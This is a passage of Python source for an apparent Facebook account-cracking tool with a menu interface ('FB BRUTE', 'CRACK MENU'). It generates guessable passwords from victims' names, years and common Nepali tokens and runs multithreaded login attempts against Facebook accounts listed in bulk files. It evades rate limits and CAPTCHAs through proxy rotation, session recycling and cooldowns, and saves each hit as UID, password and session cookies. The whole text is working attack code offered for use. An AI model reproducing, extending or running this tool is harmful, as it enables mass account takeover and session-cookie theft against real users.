            uids.append(uid)
            names.append(parts[1])
    return Targets(uids, names, literal), bad


def apply_pattern(pattern, first, last):
    """Replace 'first'/'First'/'FIRST' with the real first name (and 'last')."""
    def _repl_first(m):
        tok = m.group(0)
        if tok.isupper():
            return first.upper()
        if tok[0].isupper():
            return first.capitalize()
        return first.lower()

    def _repl_last(m):
        tok = m.group(0)
        if tok.isupper():
            return last.upper()
        if tok[0].isupper():
            return last.capitalize()
        return last.lower()

    out = re.sub(r"[Ff][Ii][Rr][Ss][Tt]", _repl_first, pattern)
    if last:
        out = re.sub(r"[Ll][Aa][Ss][Tt]", _repl_last, out)
    return out


def passwords_for_target(patterns, first, last):
    """Turn patterns into concrete passwords for one account."""
    out = []
    for pat in patterns:
        if "last" in pat.lower() and not last:
            continue
        p = apply_pattern(pat, first, last)
        if len(p) >= 6 and p not in out:
            out.append(p)
    return out


def normalize_identifier(ident):
    """Nepal helper: bare 10-digit mobile (98XXXXXXXX) -> +977..."""
    ident = (ident or "").strip()
    if re.fullmatch(r"9[678]\d{8}", ident):
        return "+977" + ident, True
    return ident, False


def build_candidates(name, identifier, extra_words=None, hint_year=None):
    """Password candidate generation (kept from fb_brute, used by single-id runs)."""
    words = []
    if extra_words:
        if isinstance(extra_words, str):
            extra_words = extra_words.split(",")
        words = [re.sub(r"[^a-z0-9]", "", str(w).lower()) for w in extra_words]
        words = [w for w in words if w]

    n = re.sub(r"[^a-z0-9]", "", (name or "").lower())
    if not n and not words:
        raise SystemExit("--name (or --words) is needed to generate passwords")

    bases = [n, n.capitalize()] if n else []
    local = re.sub(r"[^a-z0-9._-]", "",
                   (identifier or "").split("@")[0].strip().lower())
    if local and local not in bases:
        bases.append(local)

    very_common = ["123", "1234", "12345", "123456", "1234567", "12345678",
                   "123456789", "1234567890", "1", "12"]
    tokens = ["007", "143", "321", "111", "222", "333", "420", "500", "555", "666",
              "696", "777", "786", "888", "999", "000", "0000", "1111", "12321",
              "112233", "654321", "0", "00", "7", "10", "13", "21", "24", "31", "42",
              "50", "69", "70", "99", "100", "1234!", "@123", "@1", "#123", "!123",
              "!!", "1!", "123!", "pass", "password", "pwd", "admin", "love", "4321",
              "977", "np"]
    years = list(range(1970, 2012))
    if hint_year:
        years = [hint_year] + [y for y in years if y != hint_year]
    bs_years = list(range(2040, 2091))

    groups = []
    groups.append(list(bases))
    groups.append([b + s for b in bases for s in very_common])
    groups.append([b + str(y) for b in bases for y in range(2012, 2027)])
    groups.append([b + sep + s for b in bases
                   for sep in ("", "_", ".", "-")
                   for s in ("123", "1234", "1", "12")])
    groups.append([b + t for b in bases for t in tokens])
    groups.append([b + str(y) for b in bases for y in years])
    groups.append([b + str(y) for b in bases for y in bs_years])
    groups.append([b + str(i) for b in bases for i in range(100)])
    groups.append(["nepal123", "nepal12", "nepal@123", "nepal1", "nepal",
                   "kathmandu", "kathmandu123", "nepali", "nepali123",
                   "ilovenepal", "977123", "nepal@1234", "Nepal123", "NEPAL123"])
    if bases and words:
        groups.append([b + w for b in bases for w in words]
                      + [w + b for b in bases for w in words]
                      + [b + w + "123" for b in bases for w in words])
    if words:
        groups.append([w + s for w in words
                      for s in ("", "123", "1", "1234", "@123")])
    groups.append(["123456", "123456789", "password", "Password1", "password1",
                  "Password123", "12345678", "qwerty", "qwerty123", "111111",
                  "123123", "abc123", "iloveyou", "000000", "654321", "555555",
                  "11111111", "sunshine", "princess", "football", "monkey",
                  "dragon", "letmein", "welcome", "admin123", "master",
                  "qwertyuiop", "trustno1", "iloveyou1", "987654321",
                  "147258369", "159753", "741852", "321321", "1qaz2wsx"])

    out, seen = [], set()
    for g in groups:
        for p in g:
            if len(p) >= 6 and p not in seen:
                seen.add(p)
                out.append(p)
    return out


# --------------------------------------------------------------------------- #
# bulk runner (worker pool over all targets x passwords)
# --------------------------------------------------------------------------- #

class TState:
    """Per-target state. Only targets that are currently in play have one,
    so a 1,000,000 line file does not build 1,000,000 state objects."""

    __slots__ = ("resolved", "cooldown_until", "blocks", "captchas",
                 "unknowns", "attempts", "remaining", "pwds", "cursor")

    def __init__(self):
        self.resolved = None
        self.cooldown_until = 0.0
        self.blocks = 0
        self.captchas = 0
        self.unknowns = 0
        self.attempts = 0
        self.remaining = 0
        self.pwds = None
        self.cursor = 0

    # dict-style access, so the fb_brute decision logic stays the same
    def __getitem__(self, k):
        return getattr(self, k)

    def __setitem__(self, k, v):
        setattr(self, k, v)


class Targets:
    """Memory-lean target list: one entry per line, no dict per line."""

    __slots__ = ("uids", "names", "literal")

    def __init__(self, uids, names, literal):
        self.uids = uids
        self.names = names
        self.literal = literal

    def __len__(self):
        return len(self.uids)

    def __getitem__(self, i):
        uid, name = self.uids[i], self.names[i]
        if self.literal:
            return {"uid": uid, "first": "", "last": "", "display": "",
                    "passwords": [name]}
        words = name.split()
        return {"uid": uid,
                "first": words[0] if words else "",
                "last": " ".join(words[1:]),
                "display": name,
                "passwords": None}

    def __iter__(self):
        for i in range(len(self)):
            yield self[i]

    def __repr__(self):
        return "<Targets %d accounts>" % len(self)


class BulkRunner:
    def __init__(self, args, targets, pool, per_target_blocks, cookie_file,
                 checkpoint_file, on_found=None, patterns=None, per_target_est=1):
        self.args = args
        self.targets = targets
        self.pool = pool
        self.per_target_blocks = per_target_blocks
        self.cookie_path = cookie_file
        self.checkpoint_path = checkpoint_file
        self.on_found = on_found
        self.patterns = patterns or []
        # RLock: draw_status()/progress() are called WHILE this lock is held.
        # The old plain Lock deadlocked the whole run after ~50 checks.
        self.lock = threading.RLock()
        self.file_lock = threading.Lock()
        self.stop = threading.Event()
        self._est = max(1, per_target_est)
        # queue holds target indexes; passwords are built lazily per account
        self.queue = collections.deque(range(len(targets)))
        self.active = {}
        self.touched = set()
        self.resolved_counts = collections.Counter()
        self.resolved_total = 0
        self.hits = []
        self.ok = 0
        self.cp = 0
        self.ready_workers = 0
        self.start = time.time()
        self._last_progress = 0
        self.items_total = len(targets) * self._est
        self.items_done = 0
        self.attempts = 0
        self.in_flight = 0

    # ---- queue helpers ----
    def pop(self):
        with self.lock:
            if not self.queue:
                return None
            tid = self.queue.popleft()
            self.in_flight += 1
            return tid

    def complete(self, tid, requeue=False):
        """Close out one popped target (exactly once) and optionally retry it."""
        with self.lock:
            self.in_flight -= 1
            if requeue:
                self.queue.append(tid)

    def push_back(self, tid):
        with self.lock:
            self.queue.append(tid)

    def all_done(self):
        """True only when nothing is queued AND nothing is in flight, so a
        worker can never walk away while another one still holds work."""
        with self.lock:
            return (not self.queue) and self.in_flight == 0

    # ---- per-target state (created on first use, freed when done) ----
    def state_of(self, tid):
        with self.lock:
            st = self.active.get(tid)
            if st is None:
                st = TState()
                st.remaining = self._est
                self.active[tid] = st
            return st

    def _resolve(self, tid, st, status):
        """Mark a target finished exactly once (caller holds the lock)."""
        if st.resolved is None:
            st.resolved = status
            self.resolved_counts[status] += 1
            self.resolved_total += 1

    def prepare(self, tid):
        """Build this target's password list once, then reuse it."""
        with self.lock:
            st = self.active.get(tid)
            if st is None:
                st = TState()
                self.active[tid] = st
            if st.pwds is not None:
                return st.pwds
            t = self.targets[tid]
            pwds = t.get("passwords")
            if not pwds:
                pwds = passwords_for_target(self.patterns, t["first"], t["last"])
            st.pwds = pwds
            st.remaining = len(pwds)
            self.items_total += len(pwds) - self._est
            if self.items_total < self.items_done:
                self.items_total = self.items_done
            if not pwds:
                self._resolve(tid, st, "miss")
                log("[!] %s (%s): no usable password for these patterns - skipped"
                    % (t["uid"], t["display"]))
            return pwds

    def release(self, tid):
        """Drop the state of a finished target (keeps memory flat at 1M lines)."""
        with self.lock:
            st = self.active.get(tid)
            if st is not None and st.resolved is not None:
                st.pwds = None
                self.active.pop(tid, None)

    # ---- result recording ----
    def record_hit(self, target, password, status, sess, engine, wid):
        snap = cookies_snapshot(sess)
        cheader = "; ".join("%s=%s" % kv for kv in snap.items())
        name = fetch_profile_name(sess)
        hit = {"uid": target["uid"], "password": password, "status": status,
               "name": name, "cookies": snap, "cookie_header": cheader,
               "engine": engine, "worker": wid,
               "saved_at": datetime.now().isoformat(timespec="seconds")}
        with self.lock:
            self.hits.append(hit)
            if status == "CHECKPOINT":
                self.cp += 1
            else:
                self.ok += 1

        # SUCCESS  -> cookie.txt      : uid|password|cookie
        # CHECKPOINT (2FA) -> checkpoint.txt : uid|password
        if status == "CHECKPOINT":
            out_path = self.checkpoint_path
            line = "%s|%s" % (target["uid"], password)
        else:
            out_path = self.cookie_path
            line = "%s|%s|%s" % (target["uid"], password, cheader)
        try:
            with self.file_lock:
                with open(out_path, "a", encoding="utf-8") as f:
                    f.write(line + "\n")
        except OSError as e:
            log("[!] could not write %s: %s" % (out_path, e))

        tag = "CP" if status == "CHECKPOINT" else "OK"
        banner([
            "  [%s] %s  |  %s" % (tag, target["uid"], target["display"]),
            "  Password : %s" % password,
            "  Username : %s" % (name or "?"),
            "  UID      : %s" % snap.get("c_user", "?"),
            "  Cookies  : %s" % cheader,
            "  Saved    : %s" % out_path,
        ])
        if self.on_found:
            try:
                self.on_found(self, target, hit)
            except Exception:
                pass

    def progress(self):
        with self.lock:
            hits = len(self.hits)
            done, total = self.items_done, self.items_total
            att = self.attempts
            res = self.resolved_total
        rate = att / max(1e-9, time.time() - self.start)
        log("[P] %d/%d checks | %.1f/sec | hits: %d | accounts done: %d/%d" %
            (done, total, rate, hits, res, len(self.targets)))

    def snapshot_status(self):
        with self.lock:
            return {"done": self.items_done, "total": self.items_total,
                    "ok": self.ok, "cp": self.cp, "checks": self.attempts,
                    "resolved": self.resolved_total,
                    "accounts": len(self.targets)}


def bulk_worker(wid, runner):
    args = runner.args
    proxy = runner.pool.acquire() if runner.pool else None
    sess = desc = None
    cached = None
    attempts_here = 0

    def recycle(new_proxy_too=True):
        nonlocal proxy, sess, desc, cached, attempts_here
        if new_proxy_too and runner.pool:
            proxy = runner.pool.acquire()
        sess, desc, cached = establish_session(args.engine, proxy, args.lang)
        attempts_here = 0

    def ensure_session():
        """Retry hard (a dead worker would leave accounts unchecked), but do
        not retry forever when there is simply no network."""
        nonlocal proxy
        wait = 0
        for _try in range(10):
            if runner.stop.is_set():
                return False
            try:
                recycle(new_proxy_too=False)
                return True
            except Exception as e:
                if runner.pool:
                    runner.pool.mark_bad(proxy)
                    proxy = runner.pool.acquire()
                wait = min(wait + 3, 30)
                log("[w%d] session setup failed (%s) - retrying in %ds" %
                    (wid, str(e)[:90], wait))
                time.sleep(wait)
        log("[w%d] giving up on this worker (no usable session/proxy)" % wid)
        return False

    if not ensure_session():
        return
    with runner.lock:
        runner.ready_workers += 1
    log("[w%d] ready (%s, %s)" % (wid, desc, proxy or "direct"))

    while not runner.stop.is_set():
        tid = runner.pop()
        if tid is None:
            if runner.all_done():
                return                                   # everything is checked
            time.sleep(0.25)
            continue

        st = runner.state_of(tid)
        with runner.lock:
            done_now = st.resolved is not None
            cooling = time.time() < st.cooldown_until
            if done_now:
                runner.items_done += 1
        if done_now:
            runner.complete(tid)
            runner.release(tid)
            continue
        if cooling:
            # this account is in rate-limit cooldown - put it back, retry later
            runner.complete(tid, requeue=True)
            time.sleep(0.5)
            continue

        pwds = runner.prepare(tid)
        with runner.lock:
            if st.resolved is not None or st.cursor >= len(pwds):
                if st.resolved is None:
                    runner._resolve(tid, st, "miss")
                runner.complete(tid)
                runner.release(tid)
                continue
            pwd = pwds[st.cursor]
            runner.touched.add(tid)
        target = runner.targets[tid]

        if sess is None and not ensure_session():
            runner.complete(tid, requeue=True)
            return

        try:
            status, reason, r, cached = attempt_login(
                sess, target["uid"], pwd, cached,
                key_max_age=getattr(args, "key_max_age", None),
                flow=getattr(args, "flow", None))
        except KeyboardInterrupt:
            runner.complete(tid, requeue=True)
            return
        except Exception as e:
            log("[w%d] '%s' on %s failed (%s) - rotating session/proxy" %
                (wid, pwd, target["uid"], e))
            if runner.pool:
                runner.pool.mark_bad(proxy)
            try:
                recycle()
            except Exception:
                sess = None
            runner.complete(tid, requeue=True)          # retried later, never lost
            time.sleep(2)
            continue

        draw_status(runner)

        recycle_now = False
        with runner.lock:
            runner.attempts += 1
            runner.items_done += 1
            st.attempts += 1
            was_unresolved = st.resolved is None

            if status in ("SUCCESS", "CHECKPOINT"):
                st.cursor += 1
                runner._resolve(tid, st, "found")
                recycle_now = True
            elif status == "WRONG":
                st.cursor += 1
            elif status in ("BLOCKED", "CAPTCHA"):
                if status == "BLOCKED":
                    st.blocks += 1
                    n = st.blocks
                    wait = min(args.block_wait * (1.6 ** (n - 1)), 1800.0)
                else:
                    st.captchas += 1
                    n = st.captchas
                    wait = min(args.block_wait, 240.0)
                if n >= runner.per_target_blocks:
                    st.cursor += 1
                    runner._resolve(tid, st, status.lower())
                else:
                    st.cooldown_until = max(st.cooldown_until, time.time() + wait)
                    runner.items_done -= 1               # this check will be retried
                recycle_now = True
            elif status == "NO_ACCOUNT":
                st.cursor += 1
                runner._resolve(tid, st, "no_account")
            elif status == "DISABLED":
                st.cursor += 1
                runner._resolve(tid, st, "disabled")
            else:                                        # UNKNOWN
                st.cursor += 1
                st.unknowns += 1
                if st.unknowns >= 15:
                    runner._resolve(tid, st, "unknown")

            st.remaining = max(0, len(pwds) - st.cursor)
            if status == "WRONG" and was_unresolved and st.remaining <= 0:
                runner._resolve(tid, st, "miss")
            requeue = (st.resolved is None) and st.cursor < len(pwds)
            if not requeue and st.resolved is None:
                runner._resolve(tid, st, "unknown")      # never leave one hanging
            first = was_unresolved
            done, total = runner.items_done, runner.items_total

        if status in ("SUCCESS", "CHECKPOINT"):
            if first:
                runner.record_hit(target, pwd, status, sess, desc, wid)
        elif status == "WRONG":
            if done % 25 == 0:            # keep 1M-line runs readable
                log("[-] %d/%d '%s' wrong on %s (w%d)" %
                    (done, total, pwd, target["uid"], wid))
        elif status in ("BLOCKED", "CAPTCHA"):
            if n >= runner.per_target_blocks:
                log("[w%d] [!] %s: %s x%d - skipping this account, moving on" %
                    (wid, target["uid"], status, n))
            else:
                log("[w%d] [!] %s: %s (%s) - account cooling %.0fs, will retry '%s'" %
                    (wid, target["uid"], status, reason, wait, pwd))
        elif status == "NO_ACCOUNT":
            if first:
                log("[x] %s (%s): identifier not connected to any account - skipping" %
                    (target["uid"], target["display"]))
        elif status == "DISABLED":
            if first:
                log("[x] %s (%s): account disabled/locked - skipping" %
                    (target["uid"], target["display"]))
        else:
            log("[w%d] [?] %s '%s' -> %s" % (wid, target["uid"], pwd, reason))

        runner.complete(tid, requeue=requeue)
        if not requeue:
            runner.release(tid)

        if recycle_now:
            try:
                recycle()                                # fresh identity, keep working
            except Exception:
                sess = None

        # recycle this worker's session regularly (fresh datr / new proxy)
        attempts_here += 1
        if attempts_here >= args.recycle_every:
            try:
                recycle()
            except Exception:
                sess = None

        if not runner.stop.is_set():
            time.sleep(random.uniform(args.min_delay, args.max_delay))


def preflight_key_check(args, pool):
    """Read Facebook's CURRENT password-encryption key before the run."""
    proxy = pool.acquire() if pool else None
    try:
        sess, desc, ctx = establish_session(args.engine, proxy, args.lang)
    except Exception as e:
        log("[!] pre-run key check could not reach Facebook (%s) - workers will retry" % e)
        return None
    kid, pk = ctx.get("key_id"), ctx.get("pub_key")
    if not pk:
        kid, pk = refresh_public_key(sess, ctx)
    if not pk:
        log("[!] could not read the password-encryption key from the login page!")
        return None
    log("[+] latest password-encryption key: id=%s curve25519=%s..." % (kid, pk[:24]))
    return "  KEY checked : id=%s curve25519=%s..." % (kid, pk[:20])


def execute_run(args, targets, patterns, pool, cookie_file, checkpoint_file,
                on_found=None, status_cb=None):
    """Build per-target password lists, spawn the worker pool, join, summarize."""
    global STATUS_CB
    STATUS_CB = status_cb

    literal = getattr(args, "literal", False)
    # exact per-account counts are computed lazily, in the worker, so a
    # million-line file starts instantly (no giant pre-build, no caps at all)
    per_target_est = 1 if literal else max(1, len(patterns))
    total_checks = len(targets) * per_target_est

    per_target_blocks = getattr(args, "per_target_blocks", 2)
    runner = BulkRunner(args, targets, pool, per_target_blocks, cookie_file,
                        checkpoint_file, on_found,
                        patterns=patterns, per_target_est=per_target_est)

    if getattr(args, "literal", False):
        pat_desc = "(exact uid|password lines from the target file)"
    else:
        pat_desc = ", ".join(patterns[:6]) + (" ..." if len(patterns) > 6 else "")

    key_line = preflight_key_check(args, pool)

    banner([
        "  Starting check",
        "  Targets     : %d" % len(targets),
        "  Passwords   : %s" % pat_desc,
        "  Total checks: %d" % total_checks,
        "  Workers     : %d (%s)" % (args.threads, "proxies" if pool else "direct connection"),
        "  Accepted    : %s   (uid|password|cookie)" % cookie_file,
        "  2FA/checkpt : %s   (uid|password)" % checkpoint_file,
        "  Press Ctrl+C to stop anytime - hits are saved immediately.",
    ] + ([key_line] if key_line else []))

    threads = []
    for wid in range(args.threads):
        t = threading.Thread(target=bulk_worker, args=(wid, runner), daemon=True)
        t.start()
        threads.append(t)
        time.sleep(0.15)                   # stagger worker start

    try:
        while any(t.is_alive() for t in threads):
            time.sleep(0.3)
    except KeyboardInterrupt:
        print()
        log("[!] stopped by user (Ctrl+C) - shutting down workers...")
        runner.stop.set()
        for t in threads:
            t.join(timeout=3)

    mins = (time.time() - runner.start) / 60.0
    rate = runner.attempts / max(1e-9, time.time() - runner.start)
    counts = runner.resolved_counts
    resolved_done = runner.resolved_total
    untouched = []
    for i in range(len(targets)):
        if i not in runner.touched:
            untouched.append(targets.uids[i])
            if len(untouched) >= 3:
                break
    untouched_count = len(targets) - len(runner.touched)
    accepted = [h for h in runner.hits if h["status"] == "SUCCESS"]
    checkpoints = [h for h in runner.hits if h["status"] == "CHECKPOINT"]
    banner([
        "  FINISHED in %.1f min  (%.1f checks/sec, %d checks)" % (mins, rate, runner.attempts),
        "  Accounts : %d total, %d fully processed" % (len(targets), resolved_done),
        "  ACCEPTED : %d   ->  %s   (uid|password|cookie)" % (len(accepted), cookie_file),
        "  2FA/CHKPT: %d   ->  %s   (uid|password)" % (len(checkpoints), checkpoint_file),
        "     not found : %d | no account : %d | blocked : %d | captcha : %d" % (
            counts.get("miss", 0) + counts.get(None, 0), counts.get("no_account", 0),
            counts.get("blocked", 0), counts.get("captcha", 0)),
        "     disabled : %d | unknown : %d" % (counts.get("disabled", 0), counts.get("unknown", 0)),
        "  Accounts with 0 attempts: %d%s" % (
            untouched_count, ("  e.g. " + ", ".join(untouched)) if untouched else ""),
    ])
    if runner.ready_workers == 0:
        log("[!] no worker could connect - check your proxies/network.")
    return runner


# =========================================================================== #
# abishek.py style interface                                                  #
# =========================================================================== #

GREEN = '\x1b[38;5;46m'
RED = '\x1b[38;5;196m'
WHITE = '\x1b[1;97m'
YELLOW = '\x1b[1;33m'
BLUE = '\x1b[1;34m'
ORANGE = '\x1b[1;35m'
BLACK = '\x1b[1;30m'
N = '\x1b[0m'

P = '\x1b[1;97m'
M = '\x1b[1;91m'
H = '\x1b[1;92m'
K = '\x1b[1;93m'
B = '\x1b[1;94m'
U = '\x1b[1;95m'
O = '\x1b[1;96m'
Z = '\x1b[1;30m'
x = '\33[m'
m = '\x1b[1;91m'
k = '\033[93m'
h = '\x1b[1;92m'
u = '\033[95m'
b = '\33[1;96m'

LOGO = r"""
  $$$$$$$$\ $$$$$$$\          $$$$$$$\  $$$$$$$$\ $$\   $$\ $$$$$$$$\ $$$$$$$$\
  $$  _____|$$  __$$\         $$  __$$\ $$  __$$\ $$ |  $$ |\__$$  __|$$  _____|
  $$ |      $$ |  $$ |        $$ |  $$ |$$ |  $$ |$$ |  $$ |   $$ |   $$ |
  $$$$$$$\  $$$$$$$  |        $$$$$$$\ |$$$$$$$$ |$$ |  $$ |   $$ |   $$$$$\
  $$  __|   $$  __$$<         $$  __$$\ $$  __$$\ $$ |  $$ |   $$ |   $$  __|
  $$ |      $$ |  $$ |        $$ |  $$ |$$ |  $$ |$$ |  $$ |   $$ |   $$ |
  $$ |      $$ |  $$ |        $$$$$$$  |$$ |  $$ |\$$$$$$  |   $$ |   $$$$$$$$\
  \__|      \__|  \__|        \_______/ \__|  \__| \______/    \__|   \________|
"""

_dic = {'1': 'JANUARY', '2': 'FEBRUARY', '3': 'MARCH', '4': 'APRIL', '5': 'MAY',
        '6': 'JUNE', '7': 'JULY', '8': 'AUGUST', '9': 'SEPTEMBER', '10': 'OCTOBER',
        '11': 'NOVEMBER', '12': 'DECEMBER'}
_today = datetime.now()
DATE = "%d/%s/%d" % (_today.day, _dic[str(_today.month)], _today.year)

_uname = ""
STATUS_CB = None


def linex():
    print("%s====================%s=======================" % (GREEN, GREEN))


def animation(txt):
    for e in txt + "\n":
        sys.stdout.write(e)
        sys.stdout.flush()
        time.sleep(0.007)


def banner_logo():
    with PRINT_LOCK:
        print("%s%s%s  %sV2.0(%s)%s" % (ORANGE, LOGO, WHITE, RED, PLATFORM_TAG, WHITE))


def info():
    print("%s~%s CREATER    :   %sBUSINESS BOY" % (GREEN, BLUE, GREEN))
    print("%s~%s VERSION    :   %s%s (fb_brute engine)" % (GREEN, BLUE, GREEN, PLATFORM_TAG))
    print("%s~%s STATUS     :   %sFREE" % (GREEN, BLUE, GREEN))
    print("%s~%s SAVE DIR   :   %s%s" % (GREEN, BLUE, GREEN, out_dir()))


def greeting_for_now():
    hr = datetime.now().hour
    if 5 <= hr < 12:
        return "GOOD MORNING    :"
    if 12 <= hr < 17:
        return "GOOD AFTERNOON  :"
    if 17 <= hr < 20:
        return "GOOD EVENING    :"
    return "GOOD NIGHT      :"


def draw_status(runner):
    """abishek.py style live progress line (thread safe)."""
    if STATUS_CB is not None:
        try:
            STATUS_CB(runner)
            return
        except Exception:
            pass
    s = runner.snapshot_status()
    pct = (s["done"] / s["total"] * 100.0) if s["total"] else 0.0
    with PRINT_LOCK:
        sys.stdout.write(
            "\r%s[%sFB%s] %s%d/%d%s checks  %sOK[%s%d%s]%s CP[%s%d%s]%s %3.0f%%  acc %d/%d%s   "
            % (WHITE, GREEN, WHITE, WHITE, s["done"], s["total"], WHITE,
               WHITE, GREEN, s["ok"], WHITE, WHITE, GREEN, s["cp"], WHITE,
               WHITE, pct, s["resolved"], s["accounts"], N))
        sys.stdout.flush()


def ask(prompt):
    try:
        return input(prompt)
    except EOFError:
        return ""


def choose(prompt=" CHOOSE : "):
    return ask("%s%s%s" % (BLUE, prompt, WHITE)).strip()


def ask_int(prompt, default=None, minimum=1):
    while True:
        raw = ask("%s%s%s" % (BLUE, prompt, WHITE)).strip()
        if not raw and default is not None:
            return default
        if raw.isdigit() and int(raw) >= minimum:
            return int(raw)
        print("    %s! enter a whole number >= %d%s" % (RED, minimum, N))


# ---------------------------- menus ---------------------------------------- #

def restart():
    clear_screen()
    login_menu()


def back():
    main_menu()


def main_menu():
    clear_screen()
    banner_logo()
    info()
    print("%s~%s%s %s" % (GREEN, BLUE, greeting_for_now(), _uname))
    print("%s~%s TODAY DATE  : %s%s" % (GREEN, BLUE, GREEN, DATE))
    linex()
    print("%s<%s1%s> %sCRACK MENU" % (ORANGE, GREEN, ORANGE, BLUE))
    print("%s<%s2%s> %sCHECK FACEBOOK REACHABLE (key test)" % (ORANGE, GREEN, ORANGE, BLUE))
    print("%s<%s0%s> %sEXIT CMD" % (ORANGE, GREEN, ORANGE, BLUE))
    linex()
    choice = choose()
    if choice == "1":
        crack_menu()
    elif choice in ("2", "02"):
        check_connection()
    elif choice in ("0", "00"):
        animation("%s[✓] DONE - BYE %s" % (GREEN, _uname))
        sys.exit(0)
    else:
        linex()
        animation(" %s[×]%s OPTION NOT FOUND" % (RED, WHITE))
        back()


def crack_menu():
    clear_screen()
    banner_logo()
    info()
    linex()
    print("%s<%s1%s> %sCRACK FILE " % (ORANGE, GREEN, ORANGE, BLUE))
    print("%s<%s2%s> %sRESTART TOOL" % (ORANGE, GREEN, ORANGE, BLUE))
    print("%s<%s0%s> %sBACK" % (ORANGE, GREEN, ORANGE, BLUE))
    linex()
    choice = choose()
    if choice == "1":
        crack_file()
    elif choice in ("2", "02"):
        restart()
    elif choice in ("0", "00"):
        back()
    else:
        linex()
        animation(" %s[×]%s OPTION NOT FOUND" % (RED, WHITE))
        crack_menu()


# ---------------------------- the job -------------------------------------- #

def crack_file():
    linex()
    path = ask("%s<%s~~%s>%s FILE NAME🔥 : %s" % (ORANGE, GREEN, ORANGE, BLUE, WHITE))
    path = path.strip().strip('"').strip("'")
    if not os.path.isfile(path):
        linex()
        animation(" %s[×]%s FILE NOT FOUND" % (RED, WHITE))
        time.sleep(1.2)
        return crack_menu()

    # 1) what is the second column?
    linex()
    print("%s<%s1%s> %sNAME FILE      %sUID|firstname lastname" % (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
    print("%s<%s2%s> %sPASSWORD FILE  %sUID|exact-password" % (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
    linex()
    raw = choose()
    literal = (raw == "2")
    if raw not in ("1", "2"):
        literal = False

    targets, bad = parse_target_file(path, literal=literal)
    if bad:
        print("    %s! %d malformed lines skipped%s" % (RED, bad, N))
    if not targets:
        linex()
        animation(" %s[×]%s NO USABLE TARGETS IN THAT FILE" % (RED, WHITE))
        time.sleep(1.5)
        return crack_menu()

    # 2) patterns (skipped for literal files)
    patterns = []
    if literal:
        print("%s[%s•%s]%s each 'uid|password' line is tried exactly as written" %
              (WHITE, GREEN, WHITE, WHITE))
    else:
        linex()
        total = ask_int("TOTAL PASSWORD PATTERN : ")
        linex()
        print("%s'first' = real first name, 'last' = last name%s" % (YELLOW, N))
        print("%sexamples: first123   first111   first@123   First1234%s" % (YELLOW, N))
        for i in range(total):
            while True:
                p = ask("%s<%s%d/%d%s>%s PATTERN : %s" %
                        (ORANGE, GREEN, i + 1, total, ORANGE, BLUE, WHITE)).strip()
                if not p:
                    print("    %s! empty pattern%s" % (RED, N))
                    continue
                if p in patterns:
                    print("    %s! duplicate pattern%s" % (RED, N))
                    continue
                patterns.append(p)
                break

    # 3) proxy - ask first if a proxy is wanted at all
    linex()
    use_proxy = choose("DO YOU WANT TO USE PROXY (y/n) : ").lower().startswith("y")
    if use_proxy:
        linex()
        print("%s<%s1%s> %sSINGLE PROXY URL   %s(http / socks5 / user:pass ok)" %
              (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
        print("%s<%s2%s> %sPROXY FILE        %s(one proxy per line)" %
              (ORANGE, GREEN, ORANGE, BLUE, YELLOW))
        linex()
        pool = ask_proxy()
    else:
        pool = None
        print("%s    ok - direct connection (your own IP)%s" % (YELLOW, N))

    # 4) workers / block tolerance
    linex()
    dflt = 12 if pool else 2
    threads = ask_int("TOTAL THREADS : ", default=dflt, minimum=1)
    if not pool and threads > 3:
        print("%s    ! %d threads without a proxy share YOUR IP - Facebook rate-limits fast%s"
              % (YELLOW, threads, N))
    blocks = ask_int("BLOCK LIMIT PER ACCOUNT : ", default=2, minimum=1)
    linex()
    show_cookie = choose("DO YOU WANT TO SHOW COOKIE (y/n) : ").lower().startswith("y")

    # 5) run
    cfg = Config(threads=threads, per_target_blocks=blocks, literal=literal)
    run_job(targets, patterns, pool, cfg, show_cookie)


def ask_proxy():
    while True:
        raw = ask("%s<%s~~%s>%s PROXY URL OR FILE (Enter = direct) : %s" %
                  (ORANGE, GREEN, ORANGE, BLUE, WHITE)).strip().strip('"').strip("'")
        if not raw:
            print("%s    ok - direct connection%s" % (YELLOW, N))
            return None
        if os.path.isfile(raw):
            with open(raw, "r", encoding="utf-8-sig", errors="replace") as f:
                proxies = [ln.strip() for ln in f if ln.strip() and not ln.startswith("#")]
            pool = ProxyPool(proxies)
            if pool:
                print("%s    ok - %d proxies loaded%s" % (GREEN, len(pool.items), N))
                return pool
            print("%s    ! that file had no proxies - try again%s" % (RED, N))
        elif "://" in raw or re.match(r"^[\w\-.]+:\d+$", raw):
            return ProxyPool([raw])
        else:
            print("%s    ! not an existing file or a proxy URL - try again%s" % (RED, N))


class Config:
    """Everything bulk_worker() expects (same knobs as fb_brute's argparse)."""

    def __init__(self, threads=2, per_target_blocks=2, literal=False,
                 proxy_pool=None, show_cookie=True):
        self.engine = DEFAULT_ENGINE
        self.lang = "ne-NP,ne;q=0.9,en;q=0.8"
        self.threads = threads
        self.per_target_blocks = per_target_blocks
        self.recycle_every = 10
        self.min_delay = 1.0
        self.max_delay = 2.5
        self.block_wait = 120.0
        self.key_max_age = KEY_MAX_AGE_DEFAULT
        self.flow = DEFAULT_FLOW
        self.literal = literal
        self.show_cookie = show_cookie


def run_job(targets, patterns, pool, cfg, show_cookie):
    cfile = cookie_path()
    cpfile = checkpoint_path()
    clear_screen()
    banner_logo()
    info()
    linex()
    print("%s<%s~~%s>%s TOTAL ACCOUNT : %s%d" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, len(targets)))
    print("%s<%s~~%s>%s TODAYS DATE   : %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, DATE))
    print("%s<%s~~%s>%s OK/CP SAVED IN: %s%s" % (ORANGE, GREEN, ORANGE, BLUE, GREEN, out_dir()))
    linex()
    print("%s(💚) USE GOOD PROXIES / AIRPLANE MODE FOR MORE OK IDS%s" % (GREEN, N))
    linex()

    def status_cb(runner):
        s = runner.snapshot_status()
        pct = (s["done"] / s["total"] * 100.0) if s["total"] else 0.0
        with PRINT_LOCK:
            sys.stdout.write(
                "\r%s[%sFB%s] %s%d/%d%s OK[%s%d%s]%s CP[%s%d%s]%s %s%.0f%%%s  acc %d/%d%s   "
                % (WHITE, GREEN, WHITE, WHITE, s["done"], s["total"], WHITE,
                   WHITE, GREEN, s["ok"], WHITE, WHITE, GREEN, s["cp"], WHITE,
                   GREEN, pct, WHITE, s["resolved"], s["accounts"], N))
            sys.stdout.flush()

    runner = execute_run(cfg, targets, patterns, pool, cfile, cpfile,
                         on_found=None, status_cb=status_cb)

    print()
    linex()
